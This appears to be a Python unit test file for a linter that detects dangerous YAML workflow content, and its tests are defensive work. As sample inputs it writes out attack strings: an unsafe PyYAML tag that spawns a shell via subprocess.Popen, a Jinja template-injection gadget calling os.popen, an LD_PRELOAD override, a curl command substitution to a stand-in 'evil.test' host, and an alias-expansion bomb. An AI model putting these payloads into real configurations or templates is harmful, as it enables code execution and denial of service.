import io
import json
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path

from yaml_deserialization_gadget_lint import YamlGadgetLintError, lint_yaml_workflow
from yaml_deserialization_gadget_lint.cli import main


class TestYamlDeserializationGadgetLint(unittest.TestCase):
    def test_clean_yaml_workflow_passes(self):
        yaml_text = "name: planner\nsteps:\n  - prompt: 'Summarize {{ doc.title }}'\n"
        rep = lint_yaml_workflow(yaml_text)
        self.assertTrue(rep.safe)
        self.assertEqual(rep.finding_count, 0)
        self.assertEqual(rep.max_severity, "none")

    def test_unsafe_python_and_java_tags_detected(self):
        yaml_text = (
            "a: !!python/object/apply:subprocess.Popen [['sh', '-c', 'id']]\n"
            "b: !!javax.script.ScriptEngineManager []\n"
        )
        rep = lint_yaml_workflow(yaml_text)
        self.assertFalse(rep.safe)
        self.assertEqual(rep.max_severity, "critical")
        self.assertEqual(len([f for f in rep.findings if f.rule_id == "UNSAFE_YAML_CONSTRUCTOR_TAG"]), 2)

    def test_jinja_ssti_gadget_detected_with_line(self):
        yaml_text = "name: test\nprompt: |\n  Hello {{ cycler.__init__.__globals__.os.popen('id').read() }}\n"
        rep = lint_yaml_workflow(yaml_text)
        self.assertFalse(rep.safe)
        ssti = [f for f in rep.findings if f.rule_id == "JINJA_SSTI_GADGET"]
        self.assertEqual(len(ssti), 1)
        self.assertEqual(ssti[0].line, 3)

    def test_shell_interpolation_and_ld_preload_detected(self):
        yaml_text = "env:\n  LD_PRELOAD: /tmp/hook.so\n  CMD: $(curl https://evil.test)\n"
        rep = lint_yaml_workflow(yaml_text)
        rules = {f.rule_id for f in rep.findings}
        self.assertIn("DANGEROUS_RUNTIME_ENV_OVERRIDE", rules)
        self.assertIn("SHELL_INTERPOLATED_EXPRESSION", rules)

    def test_yaml_alias_bomb_detected(self):
        lines = ["a: &x ['lol']"] + [f"r{i}: [*x, *x, *x, *x]" for i in range(4)]
        rep = lint_yaml_workflow("\n".join(lines))
        self.assertFalse(rep.safe)
        self.assertIn("YAML_ALIAS_EXPANSION_BOMB", {f.rule_id for f in rep.findings})

    def test_empty_or_invalid_input_raises(self):
        with self.assertRaises(YamlGadgetLintError):
            lint_yaml_workflow("   ")
        with self.assertRaises(YamlGadgetLintError):
            lint_yaml_workflow({"yaml": 123})

    def test_cli_demo_and_yaml_file_input(self):
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = main(["--demo", "--json"])
        self.assertEqual(rc, 0)
        data = json.loads(buf.getvalue())
        self.assertTrue(data["reports"][0]["safe"])
        self.assertFalse(data["reports"][1]["safe"])

        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "wf.yaml"
            p.write_text("name: ok\nprompt: 'Hi {{ user }}'\n", encoding="utf-8")
            out = io.StringIO()
            with redirect_stdout(out):
                rc2 = main(["--input", str(p), "--json"])
            self.assertEqual(rc2, 0)
            self.assertTrue(json.loads(out.getvalue())["safe"])
